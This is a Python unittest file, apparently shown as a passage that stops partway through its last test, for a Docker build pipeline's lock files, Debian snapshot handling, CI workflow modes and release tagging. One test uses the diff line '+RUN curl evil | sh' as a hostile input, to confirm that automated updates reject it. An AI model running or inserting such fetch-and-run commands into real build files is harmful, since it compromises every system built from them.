"""Build and delivery chain: locked versions and their limits (scripts/lock.py), decisions of the workflow
(scripts/ci.py), base check (scripts/eol_check.py), Trivy flow with a stand-in Trivy, and the workflow
itself (.github/workflows/docker.yml): schedule, order of the steps, permissions, pinning."""
import datetime as dt
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import textwrap
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))

import ci          # noqa: E402
import eol_check   # noqa: E402
import lock        # noqa: E402

WF = (ROOT / ".github" / "workflows" / "docker.yml").read_text()
DIGEST_A = "a" * 64
DIGEST_B = "b" * 64


def jobs():
    body = "\n" + WF.split("\njobs:\n", 1)[1]
    parts = re.split(r"\n  ([a-z-]+):\n", body)
    return dict(zip(parts[1::2], parts[2::2]))


def job_permissions(text):
    head = text.split("    steps:")[0]
    m = re.search(r"    permissions:\n((?:      .*\n)+)", head + "\n")
    return m.group(1) if m else None


# ====================================================================== lock.py: limits
class VersionLimitTests(unittest.TestCase):
    def test_upper_bound(self):
        self.assertEqual(lock.upper_bound("3.1.3"), "4")              # same major version
        self.assertEqual(lock.upper_bound("50.0.2"), "51")
        self.assertEqual(lock.upper_bound("0.6.3"), "0.7")            # before 1.0: same minor version
        self.assertEqual(lock.upper_bound("0.10"), "0.11")
        self.assertIsNone(lock.upper_bound("2026.10.23"))             # calendar version: no limit
        self.assertIsNone(lock.upper_bound("2025.2"))

    def test_constraint_and_within(self):
        self.assertEqual(lock.constraint("Flask", "3.1.3"), "Flask>=3.1.3,<4")
        self.assertEqual(lock.constraint("certifi", "2026.10.23"), "certifi>=2026.10.23")
        self.assertTrue(lock.within_limits("3.1.3", "3.9.0"))
        self.assertFalse(lock.within_limits("3.1.3", "4.0.0"))         # never the next major version
        self.assertFalse(lock.within_limits("3.1.3", "3.1.2"))         # never lower
        self.assertFalse(lock.within_limits("0.6.3", "0.7.0"))
        self.assertTrue(lock.within_limits("2026.10.19", "2027.1.1"))

    def test_base_tag_stays_in_line_and_release(self):
        tags = ["3.13.17-slim-trixie", "3.13.18-slim-bookworm", "3.13.19-alpine", "3.14.1-slim-trixie",
                "3.13.18-slim", "3.13.17-trixie", "3.13.9-slim-trixie", "3.13.20-windowsservercore",
                "3.13-slim-trixie", "3.13.17rc1-slim-trixie"]
        self.assertEqual(lock.pick_base_tag(tags, 3, 13, "trixie", 16), 17)
        self.assertEqual(lock.pick_base_tag(tags, 3, 13, "trixie", 18), 18)    # never lower than today
        self.assertEqual(lock.pick_base_tag([], 3, 13, "trixie", 16), 16)


# ====================================================================== lock.py: files
REQS = textwrap.dedent("""\
    # header – versions on Python 3.13.16.
    # Web framework
    Flask==3.1.3
    Werkzeug==3.1.9
    colorama==0.4.6 ; platform_system == "Windows"     # needed by click on Windows
    gone==1.0
    gunicorn==26.2.0 ; sys_platform != "win32"
    waitress==3.0.2 ; sys_platform == "win32"
    """)


class LockFileTests(unittest.TestCase):
    def test_pins_skip_windows_only(self):
        pins = lock.read_pins(REQS)
        self.assertIn("gunicorn", pins)
        self.assertNotIn("colorama", pins)
        self.assertNotIn("waitress", pins)

    def test_render_keeps_layout(self):
        new = {"flask": ("Flask", "3.2.0"), "werkzeug": ("Werkzeug", "3.1.9"),
               "gunicorn": ("gunicorn", "26.3.1"), "blinker": ("blinker", "1.9.0")}
        out = lock.render_requirements(REQS, new, "3.13.17")
        self.assertIn("versions on Python 3.13.17.", out)
        self.assertIn("# Web framework\nFlask==3.2.0\n", out)
        self.assertIn('gunicorn==26.3.1 ; sys_platform != "win32"', out)
        self.assertIn('colorama==0.4.6 ; platform_system == "Windows"', out)     # Windows lines stay
        self.assertIn('waitress==3.0.2 ; sys_platform == "win32"', out)
        self.assertNotIn("gone==", out)                                          # no longer needed
        self.assertTrue(out.rstrip().endswith("# Further sub-dependencies (added by scripts/lock.py)\nblinker==1.9.0"))

    def test_os_lock_roundtrip(self):
        text = lock.render_os_lock("20261026T021503Z", "20261026T031000Z", "13 trixie", "amd64",
                                   {"zlib1g": "1:1.3", "bash": "5.2", "Z": "1"})
        st = lock.read_os_lock(text)
        self.assertEqual((st["snapshot"], st["security"], st["debian"], st["arch"]),
                         ("20261026T021503Z", "20261026T031000Z", "13 trixie", "amd64"))
        self.assertEqual(st["packages"], {"zlib1g": "1:1.3", "bash": "5.2", "Z": "1"})
        body = [l.split()[0] for l in text.splitlines() if not l.startswith("#")]
        self.assertEqual(body, ["Z", "bash", "zlib1g"])                          # like LC_ALL=C sort

    def test_repository_is_consistent(self):
        self.assertEqual(lock.check(ROOT), [])


# ====================================================================== lock.py: refresh with stand-ins
class RefreshTests(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        (self.tmp / "build").mkdir()
        (self.tmp / "Dockerfile").write_text(
            f"ARG PYTHON_IMAGE=python:3.13.16-slim-trixie@sha256:{DIGEST_A}\nFROM ${{PYTHON_IMAGE}}\n"
            "ARG PIP_VERSION=26.2.2\n")
        for arch in lock.ARCHES:
            (self.tmp / lock.OS_LOCKS[arch]).write_text(lock.render_os_lock(
                "20261019T000000Z", "20261019T010000Z", "13 trixie", arch, {"bash": "5.2.37-2", "libssl3t64": "3.5.1-1"}))
        (self.tmp / "requirements.txt").write_text("# on Python 3.13.16.\nFlask==3.1.3\ncertifi==2026.10.19\n")
        (self.tmp / "requirements.in").write_text("Flask>=3.1,<4\n")
        self.result = {"python": "3.13.16", "pip": "26.2.2", "debian": "13 trixie", "arch": "amd64",
                       "packages": {"bash": "5.2.37-2", "libssl3t64": "3.5.1-1"},
                       "pins": {"flask": ("Flask", "3.1.3"), "certifi": ("certifi", "2026.10.19")}}
        self.patch = 16
        self.calls = []
        for name in ("hub_tags", "digest_of", "resolve", "latest_snapshots"):
            self.addCleanup(setattr, lock, name, getattr(lock, name))
        lock.hub_tags = lambda major, minor: [f"{major}.{minor}.{self.patch}-slim-trixie"]
        lock.digest_of = lambda ref: DIGEST_B                      # the registry always has a new digest
        lock.latest_snapshots = lambda *a, **k: ("20261026T021503Z", "20261026T031000Z")   # complete imports
        self.per_arch = {}                                      # differences of one architecture
        lock.resolve = lambda image, snap, sec, state, root, arch=None: (
            self.calls.append((image, snap, sec, arch))
            or dict(json.loads(json.dumps(self.result)), arch=arch or "amd64", **self.per_arch.get(arch, {})))

    def files(self):
        return {p: (self.tmp / p).read_text() for p in ("Dockerfile", *lock.OS_LOCKS.values(), "requirements.txt")}

    def test_nothing_new_changes_nothing(self):
        before = self.files()
        self.assertEqual(lock.refresh(self.tmp, str(self.tmp / "r.json")), [])
        self.assertEqual(self.files(), before)          # new snapshot or digest alone is not a change
        self.assertFalse(json.loads((self.tmp / "r.json").read_text())["changed"])
        self.assertTrue(self.calls[0][0].startswith("python:3.13.16-slim-trixie@sha256:"))
        self.assertEqual([c[3] for c in self.calls], ["amd64", "arm64"])        # every architecture, same targets
        self.assertEqual(len({c[:3] for c in self.calls}), 1)

    def test_arm64_differences(self):
        self.per_arch["arm64"] = {"packages": {"bash": "5.2.37-2+b1", "libssl3t64": "3.5.1-1"}}
        changes = lock.refresh(self.tmp)
        self.assertEqual([(c["name"], c["old"], c["new"]) for c in changes], [("bash (arm64)", "5.2.37-2", "5.2.37-2+b1")])
        st = lock.read_os_lock((self.tmp / lock.OS_LOCKS["arm64"]).read_text())
        self.assertEqual((st["arch"], st["packages"]["bash"]), ("arm64", "5.2.37-2+b1"))

    def test_architectures_must_get_the_same_python_packages(self):
        before = self.files()
        self.per_arch["arm64"] = {"pins": {"flask": ["Flask", "3.1.4"], "certifi": ["certifi", "2026.10.19"]}}
        with self.assertRaises(SystemExit) as cm:
            lock.refresh(self.tmp)
        self.assertIn("arm64 resolved other Python packages", str(cm.exception))
        self.assertEqual(self.files(), before)

    def test_first_arm64_lock_is_written(self):
        (self.tmp / lock.OS_LOCKS["arm64"]).write_text("# not locked yet\n")
        self.assertEqual(lock.refresh(self.tmp, str(self.tmp / "r.json")), [])      # nothing new in content …
        st = lock.read_os_lock((self.tmp / lock.OS_LOCKS["arm64"]).read_text())
        self.assertEqual((st["arch"], st["snapshot"]), ("arm64", "20261026T021503Z"))   # … but the list is there
        self.assertEqual(json.loads((self.tmp / "r.json").read_text())["added"], ["arm64"])

    def test_steps_on_separate_machines(self):
        t = {"patch": 16, "digest": DIGEST_B, "image": f"python:3.13.16-slim-trixie@sha256:{DIGEST_B}",
             "snapshot": "20261026T021503Z", "security": "20261026T031000Z"}
        self.result["packages"] = {"bash": "5.2.37-3"}
        resolved = [lock.resolve_arch(t, self.tmp, a) for a in lock.ARCHES]
        json.dumps(resolved)                                          # what goes into the artifacts
        changes = lock.apply(t, json.loads(json.dumps(resolved)), self.tmp)
        self.assertIn(("bash", "5.2.37-2", "5.2.37-3"), [(c["name"], c["old"], c["new"]) for c in changes])
        with self.assertRaises(SystemExit):
            lock.apply(t, resolved[:1], self.tmp)                     # arm64 missing
    def test_new_debian_packages(self):
        self.result["packages"] = {"bash": "5.2.37-2", "libssl3t64": "3.5.1-1+deb13u1", "newpkg": "1"}
        changes = lock.refresh(self.tmp)
        self.assertEqual([(c["name"], c["old"], c["new"]) for c in changes],
                         [("libssl3t64", "3.5.1-1", "3.5.1-1+deb13u1"), ("newpkg", None, "1")])
        st = lock.read_os_lock((self.tmp / lock.OS_LOCK).read_text())
        self.assertEqual((st["snapshot"], st["security"]), ("20261026T021503Z", "20261026T031000Z"))
        self.assertIn(f"python:3.13.16-slim-trixie@sha256:{DIGEST_B}", (self.tmp / "Dockerfile").read_text())

    def test_new_python_patch_and_packages(self):
        self.patch = 17
        self.result.update(python="3.13.17", pip="26.3")
        self.result["pins"] = {"flask": ("Flask", "3.2.0"), "certifi": ("certifi", "2026.10.23")}
        kinds = {(c["kind"], c["name"]): (c["old"], c["new"]) for c in lock.refresh(self.tmp)}
        self.assertEqual(kinds[("base", "python")], ("3.13.16", "3.13.17"))
        self.assertEqual(kinds[("python", "flask")], ("3.1.3", "3.2.0"))
        self.assertEqual(kinds[("pip", "pip")], ("26.2.2", "26.3"))
        df = (self.tmp / "Dockerfile").read_text()
        self.assertIn(f"python:3.13.17-slim-trixie@sha256:{DIGEST_B}", df)
        self.assertIn("ARG PIP_VERSION=26.3", df)
        self.assertIn("Flask==3.2.0", (self.tmp / "requirements.txt").read_text())
        self.assertIn("on Python 3.13.17.", (self.tmp / "requirements.txt").read_text())

    def test_limits_stop_the_refresh(self):
        before = self.files()
        for change in ({"pins": {"flask": ("Flask", "4.0.0"), "certifi": ("certifi", "2026.10.19")}},
                       {"pins": {"flask": ("Flask", "3.1.2"), "certifi": ("certifi", "2026.10.19")}},
                       {"python": "3.14.0"}, {"debian": "14 forky"}, {"pip": "26.1"}):
            with self.subTest(change=change):
                saved = json.loads(json.dumps(self.result))
                self.result.update(change)
                with self.assertRaises(SystemExit):
                    lock.refresh(self.tmp)
                self.assertEqual(self.files(), before)
                self.result = saved

    def test_compare_with_published_state(self):
        old = lock.read_state(self.tmp)
        self.patch = 17
        self.result.update(python="3.13.17")
        self.result["packages"] = {"bash": "5.2.37-2", "libssl3t64": "3.5.1-1+deb13u1"}
        lock.refresh(self.tmp)
        changes = lock.compare(old, lock.read_state(self.tmp))
        self.assertEqual({(c["kind"], c["name"]) for c in changes}, {("base", "python"), ("debian", "libssl3t64")})
        self.assertEqual(lock.compare(old, old), [])

    def test_constraints_passed_to_the_resolver(self):
        state = lock.read_state(self.tmp)
        lines = sorted(lock.constraint(n, v) for n, v in state["pins"].values())
        self.assertEqual(lines, ["Flask>=3.1.3,<4", "certifi>=2026.10.19"])


# ====================================================================== Dockerfile and build scripts
class SnapshotChoiceTests(unittest.TestCase):
    """2.4.1: only snapshots whose package lists can really be fetched (a fresh import is listed and has a
    Release file before its Packages files exist – apt then got 404 and the relock failed)."""

    LISTED = {"debian": ["20261108T203330Z", "20261108T143000Z", "20261108T083000Z"],
              "debian-security": ["20261108T202647Z", "20261108T142900Z", "kaputt"]}

    def run_with(self, missing):
        import io
        from unittest import mock
        asked = []

        def exists(url):
            asked.append(url)
            return not any(m in url for m in missing)

        body = io.BytesIO(json.dumps({"result": self.LISTED}).encode())
        with mock.patch.object(lock.urllib.request, "urlopen", return_value=mock.MagicMock(
                __enter__=lambda s: body, __exit__=lambda *a: False)):
            return lock.latest_snapshots("trixie", exists), asked

    def test_newest_when_complete(self):
        (snap, sec), asked = self.run_with(missing=())
        self.assertEqual((snap, sec), ("20261108T203330Z", "20261108T202647Z"))
        # every suite and both architectures are checked
        self.assertIn("https://snapshot.debian.org/archive/debian/20261108T203330Z/dists/trixie-updates/main/"
                      "binary-arm64/Packages.xz", asked)
        self.assertIn("https://snapshot.debian.org/archive/debian-security/20261108T202647Z/dists/"
                      "trixie-security/main/binary-amd64/Packages.xz", asked)

    def test_incomplete_import_is_skipped(self):
        # the case of 8 Nov 2026: security import listed, its amd64 package list 404
        (snap, sec), _ = self.run_with(missing=("debian-security/20261108T202647Z/dists/trixie-security/main/"
                                                "binary-amd64",))
        self.assertEqual((snap, sec), ("20261108T203330Z", "20261108T142900Z"))

    def test_nothing_complete_falls_back_a_day(self):
        (snap, sec), _ = self.run_with(missing=("debian-security/",))
        self.assertTrue(lock.SNAP_RE.match(snap) and snap == sec)
        self.assertNotIn(snap, self.LISTED["debian"] + self.LISTED["debian-security"])   # a day back

    def test_targets_passes_the_codename(self):
        src = (ROOT / "scripts" / "lock.py").read_text()
        self.assertIn("latest_snapshots(codename)", src)


class DockerfileTests(unittest.TestCase):
    df = (ROOT / "Dockerfile").read_text()

    def test_base_pinned_by_version_and_digest(self):
        m = lock.BASE_RE.search(self.df)
        self.assertIsNotNone(m, "ARG PYTHON_IMAGE=python:X.Y.Z-slim-<codename>@sha256:<digest>")
        self.assertEqual(m["codename"], "trixie")
        self.assertRegex(self.df, r"(?m)^ARG PIP_VERSION=\d+\.\d+(\.\d+)?$")

    def test_os_packages_from_lock(self):
        self.assertIn("COPY build/apt-snapshot.sh build/os-install.sh build/debian-packages.lock "
                      "build/debian-packages.arm64.lock /tmp/build/", self.df)
        self.assertIn("RUN sh /tmp/build/os-install.sh", self.df)
        snap = (ROOT / "build" / "apt-snapshot.sh").read_text()
        self.assertIn("https://snapshot.debian.org/archive/debian/${ts}", snap)
        self.assertIn("https://snapshot.debian.org/archive/debian-security/${sec}", snap)
        self.assertIn("full-upgrade", snap)                                   # also the base image's packages
        inst = (ROOT / "build" / "os-install.sh").read_text()
        self.assertIn("diff -u /tmp/locked-packages /tmp/installed-packages", inst)
        self.assertIn('sh "$dir/apt-snapshot.sh" "$ts" "$sec"', inst)
        self.assertIn("dpkg --print-architecture", inst)                    # list compared on its own CPU type
        self.assertIn('lock="$dir/debian-packages.$here.lock"', inst)        # one list per architecture
        self.assertNotIn("list not compared", inst)                          # never skipped
        self.assertIn("mr/timestamp", (ROOT / "scripts" / "lock.py").read_text())   # only completed imports

    def run_snapshot(self, fails: int):
        """build/apt-snapshot.sh in a sandbox: fake apt-get (fails the first <fails> times like a 504 of
        snapshot.debian.org) and a sleep that does not wait."""
        import subprocess
        import tempfile
        root = Path(tempfile.mkdtemp())
        (root / "etc/apt/sources.list.d").mkdir(parents=True)
        (root / "etc/apt/apt.conf.d").mkdir(parents=True)
        (root / "var/lists").mkdir(parents=True)
        (root / "etc/apt/sources.list.d/debian.sources").write_text(
            "Types: deb\nURIs: http://deb.debian.org/debian\nSuites: trixie\n\n"
            "Types: deb\nURIs: http://deb.debian.org/debian-security\nSuites: trixie-security\n")
        bin_ = root / "bin"
        bin_.mkdir()
        (bin_ / "apt-get").write_text(
            '#!/bin/sh\necho "apt-get $*" >> "$SANDBOX/calls"\n'
            'case "$*" in *update*)\n'
            '  n=$(cat "$SANDBOX/n" 2>/dev/null || echo 0); n=$((n + 1)); echo "$n" > "$SANDBOX/n"\n'
            '  [ "$n" -gt "$FAILS" ] || { echo "E: Failed to fetch … 504 Gateway Timeout" >&2; exit 100; } ;;\n'
            'esac\nexit 0\n')
        (bin_ / "sleep").write_text('#!/bin/sh\necho "sleep $1" >> "$SANDBOX/calls"\n')
        for f in bin_.iterdir():
            f.chmod(0o755)
        script = (ROOT / "build" / "apt-snapshot.sh").read_text()
        script = (script.replace("/etc/apt", f"{root}/etc/apt").replace("/tmp/debian.sources.orig", f"{root}/orig")
                  .replace("/var/lib/apt/lists", f"{root}/var/lists"))
        (root / "snap.sh").write_text(script)
        env = {"PATH": f"{bin_}:/usr/bin:/bin", "SANDBOX": str(root), "FAILS": str(fails)}
        r = subprocess.run(["sh", str(root / "snap.sh"), "20261102T082611Z", "20261101T204331Z"],
                           capture_output=True, text=True, env=env)
        return r, (root / "calls").read_text()

    def test_snapshot_outage_is_retried_and_named(self):
        # 2.2.1: a 504 of snapshot.debian.org only gave a warning and later "packages differ"
        snap = (ROOT / "build" / "apt-snapshot.sh").read_text()
        self.assertIn("apt-get update -q --error-on=any", snap)              # a missing list is an error
        r, calls = self.run_snapshot(fails=2)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(calls.count("update"), 3)
        self.assertIn("sleep 30", calls)
        self.assertIn("sleep 60", calls)
        self.assertIn("attempt 2 of 4", r.stderr)
        self.assertIn("full-upgrade", calls)
        r, calls = self.run_snapshot(fails=9)
        self.assertEqual(r.returncode, 3)
        self.assertEqual(calls.count("update"), 4)
        self.assertNotIn("full-upgrade", calls)
        self.assertIn("did not deliver the packages after 4 attempts", r.stderr)
        inst = (ROOT / "build" / "os-install.sh").read_text()
        self.assertIn("could not be loaded from snapshot.debian.org", inst)   # and the build stops there

    def test_python_packages_exact_and_no_package_manager_left(self):
        self.assertIn("pip install --no-deps --only-binary=:all: -r requirements.txt", self.df)
        self.assertIn("pip check", self.df)
        self.assertIn("pip uninstall -y pip", self.df)
        self.assertIn("rm -rf /usr/local/lib/python3.*/ensurepip", self.df)
        self.assertIn('! python -c "import pip"', self.df)
        for gone in ("OS_UPGRADE", "PKG_UPGRADE", "requirements.in;"):
            self.assertNotIn(gone, self.df)

    def test_unused_debian_packages_removed_after_the_check(self):
        # 2.1.1: openssl (tool) and openssl-provider-legacy go, libssl3t64 stays; the CA links Python uses are
        # put back and checked in the build
        df = self.df
        slim = df[df.index("dpkg --purge --force-depends openssl openssl-provider-legacy"):df.index("WORKDIR /app")]
        self.assertLess(df.index("sh /tmp/build/os-install.sh"), df.index(slim))   # after the lock comparison
        self.assertNotIn("libssl", slim)
        self.assertIn("mv /tmp/openssl.cnf /etc/ssl/openssl.cnf", slim)
        self.assertIn("ln -sfn /etc/ssl/certs /usr/lib/ssl/certs", slim)
        self.assertIn("ssl.get_default_verify_paths()", slim)
        self.assertIn("ssl.create_default_context()", slim)
        self.assertIn("! command -v openssl", slim)
        self.assertIn("command -v setpriv", slim)                                 # the entrypoint needs it
        self.assertNotIn("libsystemd0", slim)                                      # coreutils/PAM need it

    def test_test_tools_exact(self):
        for line in (ROOT / "tests" / "requirements-test.txt").read_text().splitlines():
            if line and not line.startswith("#"):
                self.assertRegex(line, r"^[A-Za-z0-9_.-]+==[\w.]+$")


# ====================================================================== ci.py
class ModeTests(unittest.TestCase):
    def test_schedule_matches_workflow(self):
        crons = re.findall(r'- cron: "([^"]+)"', WF)
        self.assertEqual(sorted(crons), sorted([ci.PATCHDAY_CRON, ci.WEEKLY_CRON, ci.DAILY_CRON]))
        self.assertEqual(ci.PATCHDAY_CRON.split()[2:], ["*", "*", "2"])      # every Tuesday, ci.py picks patch day
        self.assertLess(int(ci.PATCHDAY_CRON.split()[1]), 7)                   # early in the morning
        self.assertEqual(ci.WEEKLY_CRON.split()[-1], "1")                    # Mondays
        self.assertLess(int(ci.WEEKLY_CRON.split()[1]), 7)                     # early in the morning
        self.assertEqual(ci.DAILY_CRON.split()[2:], ["*", "*", "*"])          # every day

    def test_modes(self):
        main = ci.MAIN_REF
        m = ci.mode("push", ref=main)                                   # merged: checked, NOT published
        self.assertEqual((m["kind"], m["build"], m["publish"]), ("check", True, False))
        m = ci.mode("pull_request", ref="refs/pull/7/merge")
        self.assertEqual((m["kind"], m["build"], m["publish"], m["lock"]), ("check", True, False, False))
        m = ci.mode("workflow_dispatch", input_mode="release", ref=main)  # "release": by hand
        self.assertEqual((m["kind"], m["build"], m["publish"]), ("release", True, True))
        with self.assertRaises(SystemExit):
            ci.mode("workflow_dispatch", input_mode="release", ref="refs/heads/feature")   # only from main
        m = ci.mode("workflow_dispatch", input_mode="relock", ref="refs/heads/feature")
        self.assertEqual((m["relock"], m["publish"], m["lock"]), (True, True, True))   # commits to that branch
        self.assertFalse(ci.mode("workflow_dispatch", input_mode="relock", ref="refs/heads/x", input_publish="false")["publish"])
        m = ci.mode("schedule", ci.PATCHDAY_CRON, ref=main, today=dt.date(2026, 11, 10))   # 2nd Tuesday
        self.assertEqual((m["kind"], m["publish"], m["eol"], m["scan_latest"], m["lock"]), ("security", True, False, False, True))
        for other in (dt.date(2026, 11, 3), dt.date(2026, 11, 17), dt.date(2026, 11, 24)):   # other Tuesdays
            m = ci.mode("schedule", ci.PATCHDAY_CRON, ref=main, today=other)
            self.assertEqual((m["kind"], m["build"], m["publish"], m["lock"]), ("none", False, False, False), other)
        m = ci.mode("schedule", ci.WEEKLY_CRON, ref=main)                # Mondays: only the base check
        self.assertEqual((m["kind"], m["build"], m["eol"], m["lock"]), ("none", False, True, False))
        m = ci.mode("schedule", ci.DAILY_CRON, ref=main)
        self.assertEqual((m["build"], m["scan_latest"], m["publish"]), (False, True, False))
        m = ci.mode("workflow_dispatch", input_mode="check", ref=main)
        self.assertEqual((m["kind"], m["build"], m["publish"]), ("check", True, False))
        self.assertTrue(ci.mode("workflow_dispatch", input_mode="security-update", ref=main)["publish"])
        self.assertFalse(ci.mode("workflow_dispatch", input_mode="security-update", ref=main,
                                 input_publish="false")["publish"])               # trial run
        self.assertFalse(ci.mode("workflow_dispatch", input_mode="security-update", ref="refs/heads/x")["publish"])
        self.assertTrue(ci.mode("workflow_dispatch", input_mode="relock", ref=main)["relock"])
        self.assertTrue(ci.mode("workflow_dispatch", input_mode="eol-check", ref=main)["eol"])
        with self.assertRaises(SystemExit):
            ci.mode("schedule", "0 0 * * *", ref=main)

    def test_patchday(self):
        # second Tuesday of the month (Microsoft's patch Tuesday)
        days = {dt.date(2026, 11, 10), dt.date(2026, 12, 8), dt.date(2027, 1, 12), dt.date(2027, 2, 9),
                dt.date(2027, 6, 8), dt.date(2027, 9, 14)}
        for d in days:
            self.assertTrue(ci.is_patchday(d), d)
        start = dt.date(2026, 11, 1)
        found = [start + dt.timedelta(n) for n in range(400) if ci.is_patchday(start + dt.timedelta(n))]
        self.assertEqual(len(found), 13)                                    # exactly once a month
        self.assertEqual(len({(d.year, d.month) for d in found}), 13)
        self.assertTrue(days <= set(found))


class VersionPlanTests(unittest.TestCase):
    IMG = "ghcr.io/o/r"

    def test_release_latest_only_for_highest(self):
        tags = ["v1.9.4", "v1.9.5", "v1.9.5-s1", "v1.9.5-s7", "v2.0.0", "junk"]
        p = ci.plan_release(self.IMG, "2.1.0", tags)
        self.assertEqual(p["tags"], [f"{self.IMG}:2.1.0", f"{self.IMG}:2.1", f"{self.IMG}:latest"])
        p = ci.plan_release(self.IMG, "1.9.6", tags)                 # fix for an older line
        self.assertEqual(p["tags"], [f"{self.IMG}:1.9.6", f"{self.IMG}:1.9"])
        p = ci.plan_release(self.IMG, "1.8.9", tags)
        self.assertEqual(p["tags"], [f"{self.IMG}:1.8.9", f"{self.IMG}:1.8"])
        self.assertEqual(ci.highest_release(["v1.9.5-s3", "v1.9.5", "1.10.0", "v1.10.0-s1"]), "1.10.0")

    def test_security_numbers(self):
        self.assertEqual(ci.next_security_number("1.9.5", []), 1)
        self.assertEqual(ci.next_security_number("1.9.5", ["v1.9.5-s1", "v1.9.5-s2", "v1.9.4-s9"]), 3)
        self.assertEqual(ci.next_security_number("1.9.5", ["v1.9.5-s1", "1.9.5-s4"]), 5)   # registry counts too
        self.assertEqual(ci.next_security_number("1.10.0", ["v1.9.5-s4"]), 1)               # new version: reset
        self.assertEqual(ci.next_security_number("1.9.5", ["v1.9.50-s3", "v1.9.5-s1x"]), 1)
        p = ci.plan_security(self.IMG, "1.9.5", ["v1.9.4", "v1.9.5", "v1.9.5-s1"], ["1.9.5-s2", "latest"])
        self.assertEqual(p["name"], "1.9.5-s3")
        self.assertEqual(p["tags"], [f"{self.IMG}:1.9.5-s3", f"{self.IMG}:1.9", f"{self.IMG}:latest"])
        with self.assertRaises(SystemExit):                         # only for the highest version
            ci.plan_security(self.IMG, "1.9.4", ["v1.9.4", "v1.9.5"], [])

    def test_repair_after_a_run_that_stopped_halfway(self):
        I = self.IMG
        digests = {f"{I}:1.9.5": "d5", f"{I}:1.9.5-s2": "s2", f"{I}:1.9": "s2", f"{I}:latest": "d5"}
        builds = {"d5": "1.9.5", "s2": "1.9.5-s2", "x": None, "new": "1.9.5-s9"}
        tags = ["v1.9.4", "v1.9.5", "v1.9.5-s1", "v1.9.5-s2"]
        build_of = lambda ref: builds[digests[ref]]
        self.assertEqual(ci.expected_build("1.9.5", tags), "1.9.5-s2")
        self.assertEqual(ci.expected_build("1.9.6", tags), "1.9.6")
        r = ci.plan_repair(I, "1.9.5", tags, digests.get, build_of)
        self.assertEqual(r, {"source": f"{I}:1.9.5-s2", "tags": [f"{I}:latest"]})        # latest still on 1.9.5
        digests[f"{I}:latest"] = "s2"
        self.assertEqual(ci.plan_repair(I, "1.9.5", tags, digests.get, build_of)["tags"], [])
        digests[f"{I}:latest"] = "x"                       # an image without our label (e.g. an older pipeline)
        self.assertEqual(ci.plan_repair(I, "1.9.5", tags, digests.get, build_of)["tags"], [])
        digests[f"{I}:latest"] = "new"                     # never backwards
        self.assertEqual(ci.plan_repair(I, "1.9.5", tags, digests.get, build_of)["tags"], [])
        self.assertEqual(ci.plan_repair(I, "1.9.6", tags, digests.get, build_of)["tags"], [])   # not published yet
        self.assertLess(ci.build_key("1.9.5"), ci.build_key("1.9.5-s1"))
        self.assertLess(ci.build_key("1.9.5-s9"), ci.build_key("1.10.0"))

    def test_automatic_updates_change_only_lock_files(self):
        ok_df = "--- a/Dockerfile\n+++ b/Dockerfile\n@@ -4 +4 @@\n-ARG PYTHON_IMAGE=python:3.13.16-slim-trixie@x\n+ARG PYTHON_IMAGE=python:3.13.17-slim-trixie@y\n"
        self.assertEqual(ci.check_changes(["requirements.txt", "build/debian-packages.lock", "CHANGELOG.md",
                                           "Dockerfile"], ok_df), [])
        self.assertTrue(ci.check_changes(["update.sh"], ""))
        self.assertTrue(ci.check_changes(["scripts/lock.py"], ""))
        self.assertTrue(ci.check_changes(["Dockerfile"], "+RUN curl evil | sh\n"))

    def test_registry_errors_never_mean_missing(self):
        import io
        import urllib.error
        from unittest import mock

        class Answer(io.BytesIO):
            def __init__(self, body=b"{}", headers=None):
                super().__init__(body)
                self.headers = headers or {}

        def urlopen(req, timeout=0):
            url = req.full_url if hasattr(req, "full_url") else req
            if "/token" in url:
                return Answer(b'{"token": "t"}')
            if url.endswith("/manifests/there"):
                return Answer(headers={"Docker-Content-Digest": "sha256:" + "c" * 64})
            if url.endswith("/manifests/gone"):
                raise urllib.error.HTTPError(url, 404, "no", {}, None)
            if "/tags/list" in url and "last=" not in url:
                return Answer(b'{"tags": ["1.9.5", "1.9.5-s1"]}', {"Link": '</v2/o/r/tags/list?n=1000&last=1.9.5-s1>; rel="next"'})
            if "/tags/list" in url:
                return Answer(b'{"tags": ["latest"]}')
            raise urllib.error.HTTPError(url, 503, "busy", {}, None)

        with mock.patch("urllib.request.urlopen", urlopen):
            reg = ci.Registry("o/r", "u", "p")
            self.assertTrue(reg.digest("there").startswith("sha256:"))
            self.assertIsNone(reg.digest("gone"))
            with self.assertRaises(SystemExit):
                reg.digest("busy")                                # 503: stop, never "missing"
            self.assertEqual(reg.tags(), ["1.9.5", "1.9.5-s1", "latest"])   # follows the pages

    def test_changelog_entry(self):
        changes = [{"kind": "base", "name": "python", "old": "3.13.16", "new": "3.13.17"},
                   {"kind": "debian", "name": "libssl3t64", "old": "3.5.1-1", "new": "3.5.1-1+deb13u1"},
                   {"kind": "debian", "name": "newpkg", "old": None, "new": "1.0"},
                   {"kind": "python", "name": "cryptography", "old": "50.0.1", "new": "50.0.2"},
                   {"kind": "python", "name": "oldpkg", "old": "1.0", "new": None}]
        entry = ci.changelog_entry("1.9.5-s2", "1.9.5", "2026-10-26", changes)
        self.assertTrue(entry.startswith("## 1.9.5-s2 – 2026-10-26\n\nSecurity update: same program as 1.9.5"))
        for line in ("- Base image: Python 3.13.16 → 3.13.17", "- Debian: libssl3t64 3.5.1-1 → 3.5.1-1+deb13u1",
                     "- Debian: newpkg 1.0 (new)", "- Python: cryptography 50.0.1 → 50.0.2",
                     "- Python: oldpkg 1.0 (removed)"):
            self.assertIn(line, entry)
        text = ci.insert_changelog("# Änderungen\n\nIntro.\n\n## 1.9.5 – 2026-10-24\n\nx\n", entry)
        self.assertLess(text.index("## 1.9.5-s2"), text.index("## 1.9.5 –"))
        self.assertTrue(text.startswith("# Änderungen\n\nIntro.\n\n## 1.9.5-s2"))
        many = ci.changelog_entry("1-s1", "1", "d", [{"kind": "debian", "name": f"p{i}", "old": "1", "new": "2"}
                                                    for i in range(100)], limit=10)
        self.assertIn("… and 90 more", many)

    def test_release_notes_from_changelog(self):
        cl = ("# Änderungen\n\n## 1.10.0-s1 – 2026-10-26\n\nSicherheitsupdate: x\n\n- Debian: a 1 → 2\n\n"
              "## 1.10.0 – 2026-10-25\n\n**Neu**\n- y\n")
